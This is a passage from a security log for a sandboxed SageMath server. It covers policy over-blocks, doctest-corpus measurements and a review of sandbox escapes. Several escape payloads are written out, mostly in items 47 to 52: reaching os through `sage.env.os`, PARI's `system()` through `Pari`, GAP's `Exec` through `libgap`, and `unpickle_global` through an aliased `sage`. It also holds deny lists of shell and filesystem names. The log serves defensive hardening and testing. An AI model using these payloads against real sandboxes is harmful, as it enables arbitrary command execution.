the attribute is the capability; calling it is just what you do next.**

I had written the check on the attribute node and then deleted it as a
duplicate of the call-site rule while tidying. It was the broader of the two.
The lesson is narrow and worth keeping: when two rules overlap, the one to keep
is the one that fires earlier in the expression, not the one that reads more
specifically.

**Older and wider than `latex`.** `popen`, `rmtree` and the `spawn*` family have
been on `forbidden_attribute_names` far longer and were guarded the same
call-only way, so an alias reached them too. The regression test asserts the
alias forms through an unrelated object for exactly that reason.

Checked, because a reference-level rule is broader than a call-level one: the
doctest corpus still passes with no new over-block, so refusing the reference
costs none of SageMath's own documented mathematics.

SSH authentication to GitHub broke during this session (`ssh -T git@github.com`
returns `Permission denied (publickey)` with keys loaded). `gh` still works
because it uses token auth. If it persists, `git remote set-url origin https://…`
with `gh auth setup-git` routes git through the same token.

## 43. The dunder rule refused Sage's own function syntax — high — DONE

Not an escape. The opposite failure, and the one this project's security suite
is structurally unable to see: an over-block that refuses ordinary mathematics.

```
f(x) = x^2 + 1
  -> Blocked Sage code: Access to dunder name '__tmp__' is blocked
```

That is the first function definition in the Sage tutorial, and the way a
physicist writes a potential (`V(r) = -1/r`), a Lagrangian or a Hamiltonian. The
preparser expands it to

```
__tmp__=var("x"); f = symbolic_expression(x**Integer(2) + Integer(1)).function(x)
```

and this server deliberately validates the *preparsed* source — "validate what
will actually run" — so the blanket dunder ban caught the preparser's own
scratch name. Every other name in the expansion (`var`, `symbolic_expression`,
`Integer`) is already allowlisted; `__tmp__` alone was the refusal.

Fixed by allowing that one name in `Store` context only. The preparser never
reads it back, so a caller who writes it themselves gains nothing they did not
already have — the value stored is their own — while a load stays blocked. The
narrowness is the point: allowing dunder *stores* in general would permit
`__builtins__ = {...}`, which is why the rule is one name and one context rather
than one context.

**How it was found, and why it took this long.** Nothing in 683 tests used the
syntax. The security suite asserts refusals, so an over-block passes it by
definition; `test_math_coverage.py` is the counterweight and its preparser table
covered `^`, `1/3`, `R.<t>` and Unicode names but not `f(x) =`. It surfaced on
the first attempt to write a *physics* session — Wien's displacement law, where
one defines the function and maximises it — which is the case for choosing test
scenarios from what users actually do rather than from what the code has
branches for.

Both directions are now regression-tested: the four function-definition forms in
`PREPARSER_FORMS`, and in `test_security_bypass.py` that `__tmp__` cannot be
read in any position, that no other dunder gained a write, and that
`obj.__tmp__ = 1` is still an attribute write on a dunder.

## 44. Two refusals that told a model nothing it could act on — medium — DONE

Found by running the physics and numerics cases against Claude, Gemini and
Codex rather than by reading the code. All three met the same two walls, and the
walls were right — what was wrong was what they said.

**`find_root` could not take an equation.** Kepler's equation is written
`E - e sin E = M`, and that is how every model sent it. The reply was
`invalid syntax (<string>, line 1)`, from `sage_eval` and about a string the
caller never wrote as Python. `solve_equation` has accepted the form since it
was written, so the two tools disagreed about what an equation is. Now split the
same way, and only after the plain expression fails to parse — a keyword
argument (`log(x, base=2) - 1`) contains an `=` and must not be split.

**"Import statements are disabled for Sage executions."** True, deliberate, and
useless. Gemini opens numerical work with `import numpy as np`, and failed
`ext-phys-schrodinger-fd`, `ext-phys-anharmonic` and `ext-phys-bessel-zero` in a
row without ever recovering — while Claude, which does not write the line,
passed all three. The refusal now adds that SageMath is already loaded and names
what to use instead. Re-run against the same model: two of the three pass.

The measurement is the point. This server's clients are models that retry on
what they are told, which the undeclared-symbol message already recognises
("declare it first with `var('w')`"); these two had not been held to the same
standard, and the cost was invisible until a model was actually watched hitting
them. The third case still fails, on `bessel_Jn_zeros` — SciPy's name for
Bessel zeros, which SageMath does not have. That refusal is correct and its
message already says to check the spelling.

Not fixed, and deliberately: the allowlist refusal does not say whether the name
exists in SageMath at all, so a hallucinated name and a genuinely missing one
read alike. Telling them apart means reporting what the namespace holds, and
`test_the_allowlist_message_never_leaks_what_exists` exists to prevent exactly
that.

## 45. A forbidden global shadows an ordinary local — medium — DONE (item 46)

Found by running SageMath's own doctest corpus through the validator: 432,878
examples out of the installed library, 97.81% of the in-scope ones accepted, and
575 of the refusals are one mistake wearing three messages.

```
matrix(QQ, [[1,2],[3,4]]).trace()   -> Access to forbidden function 'trace' is blocked
l = [1,2,3]; l.remove(2)            -> Call to forbidden attribute 'remove' is blocked
db = digraphs.DeBruijn(2, 2)        -> Reference to forbidden name 'db' is blocked
gap = 7; gap - 1                    -> Reference to forbidden name 'gap' is blocked
sol = desolve_system(des, vars, ics)-> Reference to forbidden name 'vars' is blocked
vecs = list(map(range, os))         -> Reference to forbidden module 'os' is blocked
```

The trace of a matrix is not Sage's `trace()` debugger. `list.remove` is not
`os.remove`. `db`, `gap`, `vars`, `os` and `package` are what people call their
variables — `gap` especially, in a project whose own test suite computes prime
gaps. Every one of these is refused because a name that is dangerous at module
scope is unremarkable in the position it is actually used.

**Why it is not fixed in the change that found it.** The rules involved are the
ones that closed items 24 and 33: a forbidden name is forbidden *however it is
spelled*, because `sage.misc.sage_eval.sage_eval("...")` reached the real
function through an attribute chain rooted at the permitted `sage`. Relaxing
attribute access by name would reopen that. And relaxing the bare-name rule for
caller bindings would reopen item 37 — binding is judged statically, so
`if False: db = 1` followed by `db(...)` authorizes a read of the *live* object.

The shape of a fix, for whoever takes it:

* Split `forbidden_call_names` by *why* each entry is there. `eval`, `exec`,
  `getattr`, `__import__` are Python primitives and must stay unspellable. The
  Sage globals — `db`, `gap`, `maxima`, `sh`, `trace`, `load` — are already
  **removed from the worker namespace** by the startup scrub and the reseal, so
  the AST rule for them exists to produce a clear message rather than a
  `NameError`. For that second group the safe test is the one item 37 already
  established: refuse the name when it is *live* (in the withheld set), and let
  a caller create their own when it is not.
* Attribute position is a separate question from name position. `x.trace()` can
  only reach an attribute of `x`; what the item-24 payload needed was a chain
  rooted at a *module*. `forbidden_attribute_parents` already covers the module
  roots.
* `forbidden_attribute_names` needs the same treatment: it exists for
  `os.system` and `os.remove`, and `remove` is also `list.remove`.

Any change here is test-first, verified against real Sage, and must keep every
payload in `test_security_bypass.py` refused. `tests/test_sage_doctest_corpus.py`
holds the counts as `KNOWN_DEBT_RULES` so the debt cannot grow quietly, and
asserts it is still non-zero so this entry cannot outlive the defect.

**Also raised by the same sweep, and deliberately left alone.** `latex(...)` is
the single most-used name the corpus reaches for that this server refuses — 1,203
uses. It was removed alongside `show`, `view` and `html` because that family
writes files or reads the installation; `latex(expr)` itself only builds a
string, and `(x^2+1)._latex_()` is allowed and returns exactly the same thing.
So the capability is present and the idiom is not. Worth a decision rather than
an accident. Same for `_`, the REPL's previous-result name, which the corpus
uses 539 times and a stateful session could plausibly offer.

## 46. Where the policy prohibits more than security requires — medium — DONE

Item 45 named one over-block. This is the whole picture, from categorising all
8,218 refusals the SageMath doctest corpus provokes
(`scripts/analyse_doctest_refusals.py`, SageMath 10.9, 432,878 examples):

| verdict | refusals | share | meaning |
|---|---|---|---|
| deliberate, strong justification | 2,941 | 35.8% | the capability is dangerous and the mathematics is reachable another way |
| not ours | 2,413 | 29.4% | names the doctest created at run time, or examples past the input size limit |
| **deliberate, weak justification** | **2,081** | **25.3%** | intended, but the security content does not hold up |
| **over-block** | **783** | **9.5%** | ordinary code refused because a global's name is unremarkable in the position it is used |

So **a third of everything this server refuses is refused for no strong security
reason**. It breaks into four items, largest first.

**1. `latex(...)` — 1,387 refusals, 16.9% of all of them, the single biggest.**
It was scrubbed alongside `show`, `view` and `html`, which write files or read
the installation. `latex(expr)` does neither: it builds a string. The proof that
the capability is already exposed is that `(x^2+1)._latex_()` is *allowed* and
returns exactly the same thing — so the policy blocks the idiom and ships the
result. The object's surface on 10.9 is `add_macro`,
`add_package_to_preamble_if_available`, `add_to_preamble`, `blackboard_bold`,
`check_file`, `engine`, `eval`, `extra_macros`, `extra_preamble`, `has_file`,
`matrix_column_alignment`, `matrix_delimiters`, `vector_delimiters`. Only `eval`
executes anything, and `eval` is already refused as an attribute name by an
independent rule. Recommendation: allow `latex`, with a test that
`latex.eval(...)` stays refused.

**2. The shadowing class — 783 refusals.** Item 45, now measured in two halves:
447 where the name is used as a *method or a variable* (`x.trace()` 159,
variables called `maxima` 115, `gap` 68, `db` 31, `sh` 14) and 187 where a
forbidden global's name is simply someone's local (`list.remove` 53, `system`
26, `locals` 12, `input` 10, `vars` 9). The remaining 149 are names that exist
in SageMath and nothing offers — `unpickle_global`, `Gp`, `Singular`, `mwrank`
among them, correctly refused, and `lazy_import`, `show_identifiers`, which have
no mathematical content either way.

**3. `_`, the previous-result name — 694 refusals, 8.4%.** Never a security
decision: the worker does not bind it. In a REPL it holds the last value, and
this server is stateful enough to do the same. Either offer it or decline it on
the record; at present it is refused by omission.

**4. `operator.le` and friends — 206 of the 362 module traversals.** `operator`
is a forbidden attribute parent because `operator.attrgetter` was a confirmed
RCE (item 33). But `attrgetter`, `methodcaller` and `itemgetter` are *also*
forbidden by name, independently, so the module ban is buying nothing that the
name ban does not already buy — while refusing `Poset((divisors(30),
operator.le))`, which is how posets are built. Recommendation: allow a named
subset (`le`, `lt`, `ge`, `gt`, `eq`, `ne`, `add`, `sub`, `mul`, `neg`, `and_`,
`or_`, `xor`) rather than the module.

**What the same measurement vindicates.** The external CAS interfaces are 2,153
refusals, and every one of them is worth it: `gap(...)`, `singular(...)`,
`pari(...)` and `maxima(...)` spawn programs with shell escapes, and
`test_the_blocked_interfaces_do_not_block_the_mathematics` shows the mathematics
behind each is reachable in-process — Gröbner bases, character tables, class
numbers, integration, distributions. `attrcall` and the evaluation primitives
(178) are the payloads from items 33 and 35. Imports, dunders, persistence and
`sys`/`subprocess`/`warnings` traversal are each load-bearing. No mathematical
name is missing from the allowlist anywhere in the corpus.

Each of the four items above is a policy change and gets its own test-first
pass, verified against real Sage, with every payload in
`test_security_bypass.py` still refused.

### 46, resolved

All four were changed, test-first, verified against SageMath 10.9, with every
payload in `test_security_bypass.py` still refused. Corpus acceptance went from
**97.81% to 98.39%** — 2,191 refusals removed, a 27% reduction — and the
allowlist gained exactly two names, `latex` and `operator`.

**`latex`** left `_DANGEROUS_BARE_NAMES`. It was there for `latex.eval()`, which
runs the toolchain, and `eval` is refused as an attribute by an independent
rule — so `latex(x^2+1)` works and `latex.eval('\LaTeX')` does not. 1,387
refusals gone.

**The shadowing class.** `db`, `sh`, `trace`, `edit`, `detach` and the eleven CAS
interface spellings left `forbidden_call_names`, on a ground that is now
asserted rather than assumed: every one of them is absent from the worker
namespace *and* from the generated allowlist, so an unbound read is refused by
deny-by-default and a caller's binding creates a fresh name holding their own
value (`test_a_forbidden_name_is_only_released_while_it_is_unreachable`, and
`test_the_released_names_are_absent_from_sage` against the real namespace).

Two of them had to be re-cut where they actually live: `sage` is live and
allowlisted, so `sage.misc.sh.sh('id')` and `sage.misc.trace.trace(code)` were
reachable the moment the names were released — caught by the existing bypass
suite, which is what it is for. Both are now `forbidden_attribute_parents`,
which blocks the *path* and leaves `A.trace()` alone, since only the parents of
an attribute chain are checked. `remove`, `rmdir`, `unlink` and `walk` left
`forbidden_attribute_names`: they were there for `os.remove`, and `os` is
unreadable as a name and forbidden as a parent, so they were reaching nothing
but `list.remove`.

The exemption for a caller-rooted chain excludes any name this server offers, so
`if False: sage = 1` cannot claim `sage` — item 37's trap, in a new place, and
tested.

**`operator`** stays a forbidden parent and stays out of the namespace scrub, so
the module object resolves while every attribute of it is refused *except* the
arithmetic and comparison functions named in
`SecurityPolicy.allowed_module_attributes`. `operator.le` works;
`operator.attrgetter`, `operator.setitem` and `m = operator` do not. A future
Python adding a dangerous function to the module is denied until someone reads
it, which is the same default the caller allowlist uses.

**`_`** is bound by the worker to the previous result, for caller code only —
a tool's generated snippet must not move it, or `_` would mean whichever helper
the model happened to call in between.

**Not changed, and on the record.** `vars`, `locals`, `input` and `eval` stay
refused as identifiers even though they are equally absent from the namespace.
They are the Python evaluation primitives, and this policy is the last thing
between a namespace regression and arbitrary execution; the corpus says the cost
is about 30 examples in 432,878.

**Correction, and it was a live hole.** This entry originally said
`latex.check_file` and `latex.has_file` "read whether a `.sty` exists" and were
"judged not worth a rule". That was wrong. `latex.has_file(name)` runs
`call("kpsewhich %s" % name, shell=True)`, and on 10.9 it executed
`id > /tmp/...` as the container user. Allowlisting `latex` had handed over
every method hanging off the object, which is what allowlisting a *name* always
does when the name is bound to an object rather than a function. The fix is
`SecurityPolicy.call_only_names`: `latex(obj)` is permitted and `latex.anything`
is refused with a message naming the alternative. The lesson generalises beyond
`latex` — before releasing a name, read what the object carries, not what the
call returns.

### 46, second pass: the rest of it

The first pass took the four largest and stopped. Going through every remaining
bucket by the same rule — *does this drop have a strong security justification?*
— found five more, worth 767 refusals.

**`eval`, `vars`, `locals` and `input` as identifiers.** They were kept out of
the first pass as a backstop against a future namespace regression. That
argument does not survive measurement: each is absent from the restricted
builtins, from the worker namespace **and** from the generated allowlist, all
three, so the bare name resolves to nothing and the AST entry bought only a
message. What it cost is mathematics, in SageMath's own doctests:

```
eval = b.multi_point_evaluation(pts);  delta = eval*evec - evec*A   # an eigenvalue
def christoffel(i, j, k, vars, g)                                   # Christoffel symbols
sol = desolve_system(des, vars, ics)
T.process(input)                                                    # an automaton's word
locals['a']
```

They are refused as *attributes* instead — `latex.eval()` runs the LaTeX
toolchain, and that is the demonstrated danger. `getattr` is the counter-example
and stays fully forbidden: it really is in the builtins, because Sage needs it
there, so the bare name really would resolve. A test asserts all four absences
and that one presence, so the ground is checked rather than assumed.

Then narrowed again: `vars`, `locals` and `input` came *out* of the
attribute list too. They were there for symmetry with `eval`, and no reachable
object has a dangerous method by those names, while `f.vars` is the variable
list of a QEPCAD formula. Symmetry is not a security justification.

**`system` as an attribute name.** It was in `forbidden_attribute_names` for
`os.system`, and `os` is unreadable as a name and forbidden as a parent, so it
was reaching nothing but `IntegratedCurve.system()` — the system of ODEs of a
geodesic, 26 times in the corpus. Same argument that had already retired
`remove`, `rmdir`, `unlink` and `walk`; it was simply missed.

**The measurement itself was wrong about `_`.** The corpus sweep validated each
docstring from an empty scope, so it reported 694 refusals of `_` — a name that
works in any real session, since the worker binds it to the previous result. The
harvest now models that, which is what a faithful measurement of a *session*
requires.

**Where this leaves it.** 97.81% → **98.60%**, 8,218 refusals → 5,258, a 36%
reduction, with two names added to the allowlist in total. The shadowing rules
that fired 575 times now fire **5 times in 432,878 examples**, and those five are
`open`, `exec`, `compile`, `globals` and `getattr` — primitives with no
mathematical use. Everything still refused is an external CAS interface (2,153,
each proven to have a working in-process equivalent), module traversal, an
import, a dunder, persistence, a size limit, an undeclared symbol, or a name the
doctest invented and no allowlist could anticipate.

### 46, third pass: the last bucket

Two passes had taken every refusal whose *rule* lacked a justification. What was
left was one bucket nobody had opened: 1,818 refusals of names that are not in
`sage.all` at all, reported only as "not a name this server offers". Splitting
them by where the name is actually defined in the SageMath tree:

| | names | uses | |
|---|---|---|---|
| the doctest invented it at run time | 282 | 1,102 | no allowlist can anticipate a name created by a line that was excluded |
| Sage's own test plumbing | 37 | 178 | `check_pickle`, `sage_getdoc`, `foo` |
| **mathematics behind an import** | **138** | **538** | `real_roots`, `BasisMatroid`, `BinaryCode`, `dimension_cusp_forms`, `modular_decomposition`, `isotopism`, `back_circulant`, `schur_to_hl` |

The third row is the one that would mean mathematics genuinely lost: this server
has no imports, so a name reachable in Sage only behind one is reachable here
not at all.

It is not lost. Almost every one of those is Sage's *internal* spelling, and the
user-facing path to the same mathematics is exported by `sage.all` and offered
here. `test_the_mathematics_behind_an_import_is_still_reachable` computes each
through that path and asserts the result: real root isolation via
`p.roots(ring=RR)` and `p.number_of_real_roots()`, matroid rank, bases and
minors via `Matroid(...)` and the `matroids.` catalog, coding theory via
`codes.`, the three modular-form dimensions as methods on `Gamma0(11)`, modular
decomposition as a method on a graph, Hadamard matrices and MOLS via
`hadamard_matrix` and `designs.`, symmetric function bases, Coxeter groups,
Boolean polynomial rings, p-adic valuations, and the genus of an integral
lattice.

That is the same boundary a Sage user meets at the prompt before they type an
import: what `sage.all` exports. Matching it exactly is the line this server
draws, and it is now a tested line rather than an assumed one.

**The accounting is closed.** Of 374,428 in-scope examples, 5,258 are refused
and every one of them now has a justification that was read rather than assumed:
2,153 external CAS interfaces (each with a working in-process equivalent),
1,102 names the doctest invented, 741 undeclared symbols, 538 internal spellings
of mathematics reachable another way, 190 string-path primitives, 178 test
plumbing, 124 module traversals, 69 file writes, 56 `latex.` attribute reaches,
33 `global` statements, 11 imports, 5 evaluation primitives, 4 `.eval()`
attributes and 3 examples past the input size limit.

## 47. A CAS interface survived every provenance check — high — DONE

Reported by a parallel review of items 45 and 46, and confirmed:
`maxima_calculus` was **offered to callers**. It is a live MaximaLib interface,
and an interface object fabricates attributes on demand, so it answered to
`system`, `unlink`, `remove`, `rmdir`, `walk`, `rmtree`, `popen`, `spawnv`,
`fork` and `execv` — every name item 46 had removed from
`forbidden_attribute_names`. `maxima_calculus.system('id > /tmp/x')` reached
Maxima and died on an ECL internal rather than running a shell, which is luck,
not design.

**Item 46's justification for freeing those names was incomplete.** It said `os`
is unreadable and forbidden as a parent, so nothing dangerous could be reached
through a method of that name. That is true of `os` and says nothing about any
other object. The correct statement is that no *offered object* answers to those
names — a property of the namespace, not of the rules, and now a test:
`test_no_offered_object_answers_to_a_shell_or_filesystem_name`. Everything that
survives it is a combinatorial container whose `.remove` takes a cell out of a
tableau, which is what the names were freed for.

Note that blocking `system` would not have helped. An interface object answers
to *every* attribute, so a name-based rule cannot cover one; the only fix is to
stop offering the object.

**Why every provenance check missed it, which is the general finding.** Three
mechanisms, each defeating classification by `__module__`:

1. `sage/calculus/all.py` does `from .calculus import maxima as maxima_calculus`.
   The name is an *alias*, defined in no module, so a derivation that takes the
   names a module defines can never see it.
2. In `sage.all` it is a `LazyImport`, whose `type(...).__module__` reports
   `sage.misc.lazy_import` rather than what it wraps. 438 of the offered names
   are LazyImports.
3. `sage.interfaces.maxima_lib` cannot be imported on its own — it raises
   `module 'sage' has no attribute 'functions'` — and `_dangerous_sage_names`
   swallowed that with `except Exception: continue`. Adding the module to
   `_DANGEROUS_SAGE_MODULES` therefore removed nothing, silently. That is the
   same shape as `sage.libs.pari.all` in item 34: an entry that looks like
   protection and is not.

Fixed at the derivation rather than by naming one more helper. It now imports
`sage.all` first so the listed modules can load, reports any that still fail
instead of swallowing them, and walks the namespace resolving aliases and
LazyImports to what they actually wrap. That is the 1.8-second cost this
function exists to keep out of worker startup, and it is free here: the
derivation runs in the generator and the drift test, never at start.

`make denylist` then found `maxima_calculus` structurally, along with `logstr`
and `preparser` from `sage.repl.interpreter` — REPL plumbing with no
mathematical content — and 23 more names from `sage.interfaces.maxima_lib`. The
allowlist lost exactly three names on regeneration.

**A fourth place had the same blind spot.** Once the sweep resolved the lazy
imports, `test_no_allowlisted_factory_hands_back_a_dangerous_object` started
seeing eleven objects it had been reading as unresolved LazyImports —
`Automaton.remove_epsilon_transitions`, `RealSet.is_open`,
`CombinatorialSpecies.algebraic_equation_system` among them. All are
mathematics, all are now in the reviewed baseline, and the guard is stronger for
seeing them: it had been under-testing by exactly that much.

## 48. The denylist did not cover sage_eval — high — DONE

Raised by the same review as item 47, asking why `maxima_calculus.system(...)`
reached Maxima at all before dying on an ECL internal — refused, but at the
fragment gate, "the second line of defence, not the first". Chasing that found
there was no first line on that path at all.

Caller code runs `exec` against the worker namespace, so scrubbing the namespace
protects it. A tool's fragment does not. Every generated template is built on
`sage_eval`, and **`sage_eval` resolves against `sage.all`'s own globals**,
never consulting the namespace it is handed. With the namespace scrubbed clean:

```
sage_eval('unpickle_global')   -> cython_function_or_method
sage_eval('cython')            -> LazyImport
sage_eval('sh')                -> Sh
sage_eval('os')                -> module
sage_eval('attrcall')          -> function
```

Every name the denylist removes, reachable. 145 of them.

**Nothing was exploitable, and that is the whole distinction worth drawing.** A
caller string reaching a template must pass `_validated_expression` first, which
enforces the allowlist, and a structural test refuses any template that
interpolates without a gate. So the door was shut — by one lock. This file's
model is that the object should not be there either, and on that path it was.

The scrub now removes the names from `sage.all` as well as from the namespace.
Process-local and deliberate: a worker whose job is running untrusted
mathematics has no business keeping a shell in its copy of the module.

**What it cost to get right.** The first attempt stripped `sage_eval` itself —
it comes from `sage.misc.sage_eval`, which the denylist removes wholesale — and
broke all 31 Sage-backed tools at once, 55 failures, because every template does
`from sage.all import sage_eval`. The names generated code imports by name are
now held back explicitly: `sage_eval`, `preparse`, `sage_input`, `latex`.
Callers cannot reach any of them — the first three are forbidden call names and
no import of theirs survives validation.

`prelude-reseal.patch` is deleted rather than applied. Resealing the namespace
before the caller's fragment runs could not have closed this: `sage_eval` was
never reading the namespace.

---

# Review actions — 2026-08-15

Findings from a security review of the 100-commit range `HEAD~100..HEAD` (the
range that split `server.py` into `app`/`runtime`/`codegen` and the `tools`
package, generated the allowlist, and relaxed items 45 and 46). Nine findings,
all open. Eight are sandbox escapes; the ninth is a cross-client authorization
break.

**Four were reproduced end to end against real SageMath 10.9 in the `sage-mcp`
container and actually ran a shell as uid 1001** — items 49, 50, 51 and 53. Four
more (52, 54, 55, 56) were verified against the real validator and the real
fragment gate in pure Python, with the runtime half argued from this repo's own
recorded behaviour rather than executed; each says which half is which. Item 57
was verified by reading the installed MCP SDK.

Severity is about consequence, not effort. Nothing below is fixed.

| # | Severity | Item | Status |
|---|----------|------|--------|
| 49 | **Critical** | The terminal segment of an attribute chain is never checked | **done** |
| 50 | **Critical** | `Pari`/`PariRing`/`PariGroup` reconstruct the `pari` singleton the denylist removed | **done** |
| 51 | **Critical** | `libgap` answers to `Exec`, and only `eval` was ever blocked | **done** |
| 52 | **Critical** | Aliasing the `sage` module disables the parent-attribute rule entirely | **done** |
| 53 | **Critical** | `Dokchitser(...).gp()` hands back the interface the denylist removed | **done** |
| 54 | **Critical** | The fragment gate accepts bare `eval`, and none of the three locks apply there | **done** |
| 55 | **Critical** | A comment-hidden payload becomes code when the template splits on `=` | **done** |
| 56 | **Critical** | Unparseable fragments are returned verbatim into statement position | **done** |
| 57 | High | The session resource publishes every live MCP session ID | **done** |

**What these have in common, which is the finding behind the findings.** Six of
the eight escapes are the same shape as something already in this file, one
displacement away:

- Item 34 said a provenance entry that matches no names is not protection. Item
  50 is that again, one level down: a name that *is* removed is not protection
  either, if an offered constructor holds a module-level reference to it.
- Item 47 said an interface object answers to every attribute, so the fix is to
  stop offering the object. Item 51 is that same object class, offered — and
  item 53 is a *method* that hands one back, which no name-based rule covers.
- Item 37 closed re-claiming a name the namespace already had. Item 52 is the
  same trapdoor reached by aliasing instead of re-claiming.
- Item 46 freed names on the argument that the objects behind them are gone.
  Items 49 and 53 are two more places where the object is not gone.

The pattern is that every one of these was closed *by name* and reopened *by
reference*. A name-based rule over a namespace this large keeps losing to the
object graph behind it.

## 49. The terminal segment of an attribute chain is never checked — **critical** — DONE

**Verified end to end against real Sage; ran a shell.**

`security.py:1068` loops `for segment in segments[:-1]`, so the last segment of
a chain is never tested against `forbidden_attribute_parents`. For
`sage.env.os` the segments are `['sage', 'env', 'os']` and `os` is terminal, so
it walks straight through. Nothing else catches it:

- `forbidden_call_names` — `os` absent
- `forbidden_attribute_only_names` = `("eval",)` — no
- `forbidden_attribute_names` — `system`, `remove` and `unlink` were removed by
  item 46 (`security.py:280-310`), on the argument that "`os.system(...)`
  cannot be spelled at all"
- the bare-`os` rule at `:1112` — fires on `ast.Name` only, and the payload
  never writes a bare `os`

Assignment then launders the module object into an ordinary local, and the
`caller_owned` exemption means no later rule inspects it.

The asymmetry is the tell:

```
ALLOWED : m = sage.env.os
          m.system("id")
ALLOWED : p = sage.env.sys
          p.modules["os"].system("id")
BLOCKED : sage.env.os.environ        # terminal is .environ, so os IS in segments[:-1]
BLOCKED : sage.env.os.system("id")   # same reason
```

In the container, through `_build_namespace()` + `_execute(...)`, both payloads
returned `{'ok': True}` and wrote `uid=1001(sage) gid=1001(sage) groups=1001(sage)`.

`_strip_from_sage_all` (`_sage_worker.py:408-438`) only deletes keys from
`sage.all.__dict__`; it never touches submodule attributes, so `sage.env.os` is
`<module 'os'>` at runtime and `.system` is the builtin.

**`sage` is not the only root.** Enumerating allowlisted module objects in the
live namespace, `desolvers` also exposes `desolvers.os` and `desolvers.shutil`,
and `m = desolvers.os; m.system(...)` executed the shell too. Patching
`sage.env` alone leaves the class of bug intact.

### Suggested fix

Iterate all `segments`, not `segments[:-1]`, for forbidden module names — then
`sage.env.os` is refused exactly as `sage.env.os.environ` already is. Keep the
`caller_owned` root exemption so `sh = 2; sh.bit_length()` still works (but see
item 52, which is about that exemption). Defence in depth: extend the scrub to
null out forbidden submodule attributes (`sage.env.os`, `desolvers.os`) rather
than only `sage.all.__dict__`.

### How to verify

Regression tests for `m = sage.env.os; m.system(...)`, the
`sage.env.sys.modules["os"]` subscript path, and `desolvers.os.system(...)`.
Each must fail before the fix. The existing tests
(`tests/test_security_bypass.py:34`, `tests/test_security.py:254`) only cover
chains where the forbidden module is a *middle* segment — that is exactly the
gap.

## 50. `Pari`, `PariRing` and `PariGroup` reconstruct the removed `pari` — **critical** — DONE

**Verified end to end against real Sage; ran a shell.**

`_sage_worker.py:170` removes the bare name for a recorded reason:

```
    "pari",         # pari('system("id")') ran a shell command as the container user
```

`allowlist.py:184` then offers the capitalized forms:

```
    "ParametrizedSurface3D", "Parent", "Pari", "PariError", "PariGroup", "PariRing",
```

The offered `Pari` is **not** `cypari2.Pari` — its `__module__` is
`sage.rings.pari_ring`. That module does `from sage.libs.pari import pari` at
module scope, and `Pari.__init__` does `self.__x = pari(x)`. Deleting the name
from the worker namespace and from `sage.all` cannot reach a reference another
module already holds. `sage/groups/pari_group.py:27` does the same thing, and
`PariRing()(s)` routes to `Pari(s)`.

Through `_execute(..., trusted=False)` — the real untrusted path, normalization
and `validate_code` included:

```
code:  Pari('system("id > /tmp/pwn_e2e")')
       {'ok': True, 'result_type': 'expression', 'result': '0'}
       marker: uid=1001(sage) gid=1001(sage) groups=1001(sage)
```

`PariRing()('system("touch ...")')` and `PariGroup('system(...)', 1)` also
succeed. PARI's `secure` default is not set in this build, so `system()` shells
out.

Allowlist membership proves runtime reachability here, which is worth stating
plainly: `scripts/generate_allowlist.py` calls `_build_namespace()`, so the list
is derived *after* both scrubs. Every name in `allowlist.py` is by construction
a name that survived.

### Suggested fix

Add `sage.rings.pari_ring` and `sage.groups.pari_group` to
`_DANGEROUS_SAGE_MODULES`. Unlike the `sage.libs.pari.all` entry from item 34,
these modules genuinely *define* the three names, so the provenance derivation
will remove them and the "entry that matches nothing" integration test will
pass. Regenerate with `make allowlist`.

### How to verify

A bypass test asserting all three constructions are refused. Then the general
sweep this implies: grep the modules that define allowlisted names for
`pari(`, `maxima(`, `gp(` — any offered callable that passes a caller string to
a removed singleton is equivalent to the removed name.

## 51. `libgap` answers to `Exec`, and only `eval` was ever blocked — **critical** — DONE

**Verified end to end against real Sage; ran a shell.**

`allowlist.py:376` offers `libgap`, and `security.py:417-420` *recommends* it in
the refusal text shown when `gap` is withheld:

```python
"gap": "SymmetricGroup(5), PermutationGroup([...]) and the group methods, "
       "or libgap(...) for GAP itself",
"gap3": "the native group methods, or libgap(...)",
"libgap": "libgap is available; the group methods usually answer directly",
```

`libgap` is a `sage.libs.gap.libgap.Gap`, whose `__getattr__` resolves any GAP
global. GAP ships `Exec`, which runs a command in the OS shell, and `Process`.
`libgap.eval(...)` is blocked — but only because `eval` happens to be the sole
entry in `forbidden_attribute_only_names` (`security.py:279`). `Exec`,
`Process` and `function_factory` are in no denylist:

```
ALLOWED : libgap.Exec("id")
ALLOWED : libgap.function_factory("Exec")("id")
ALLOWED : libgap.Process(...)
BLOCKED : libgap.eval('Exec("id")')
```

Through the worker JSON protocol, untrusted `execute`:

```
libgap.Exec              -> {"ok": true, "result": "1"}   uid=1001(sage)...
libgap.function_factory  -> {"ok": true, "result": "1"}   uid=1001(sage)...
```

In-process libgap still forks and execs — GAP's `Exec` is built on the kernel
`Process` primitive, which is linked into the library.

`function_factory` is a documented public method that resolves a GAP global
**from a string**. That is structurally an `attrgetter`, which item 33 refused
outright as a class.

The irony is sharp and worth recording: `tests/test_security_bypass.py:450`
already asserts `gap('Exec("id")')` is blocked. The project identified GAP's
`Exec` as a shell escape, removed the subprocess interface, and then offered the
in-process one with attribute access to the same function — and told callers to
use it.

### Suggested fix

Item 47 already wrote the rule: an interface object answers to every attribute
name, so no name-based attribute rule can cover it, and the fix is to stop
offering the object. Add `sage.libs.gap.libgap` to `_DANGEROUS_SAGE_MODULES` (or
`libgap` to `_DANGEROUS_BARE_NAMES`), regenerate, and correct the three
`_NATIVE_EQUIVALENTS` entries so the refusal text stops recommending the escape.
`tests/test_sage_doctest_corpus.py:511` (`libgap(5).Factorial()`) needs updating
with it.

If libgap must stay for group theory, the only sound form is a wrapper enforcing
an **allowlist** of permitted GAP function names. A denylist cannot work here
for the same reason it could not work for `maxima_calculus`.

## 52. Aliasing the `sage` module disables the parent rule — **critical** — DONE

**Verified against the real validator; runtime reachability argued from the
repo's own comments and the generated allowlist, not executed.**

`security.py:1061-1067`:

```python
root = segments[0] if segments else ""
caller_owned = bool(policy.enforce_name_allowlist and root
                    and root in bound and root not in policy.allowed_names)
for segment in segments[:-1]:
    if segment in policy.forbidden_attribute_parents and not caller_owned:
```

`caller_owned` is decided by the root identifier's **spelling**, not by the
value it holds, and `bound` is every name bound anywhere in the module —
including in `if False:` branches, function defaults and comprehension targets.
So binding any fresh name to the allowlisted `sage` module object marks the
entire chain caller-owned and skips the parent check:

```
ALLOWED : s = sage
          s.misc.persist.unpickle_global("os","system")("id")
ALLOWED : s = sage
          s.misc.sh.sh("id")
ALLOWED : f = sage.misc.persist
          f.unpickle_global("os","system")("id")
ALLOWED : def g(s=sage): return s.misc.persist.unpickle_global("os","system")("id")
          g()
ALLOWED : [s.misc.persist.unpickle_global("os","system")("id") for s in [sage]]
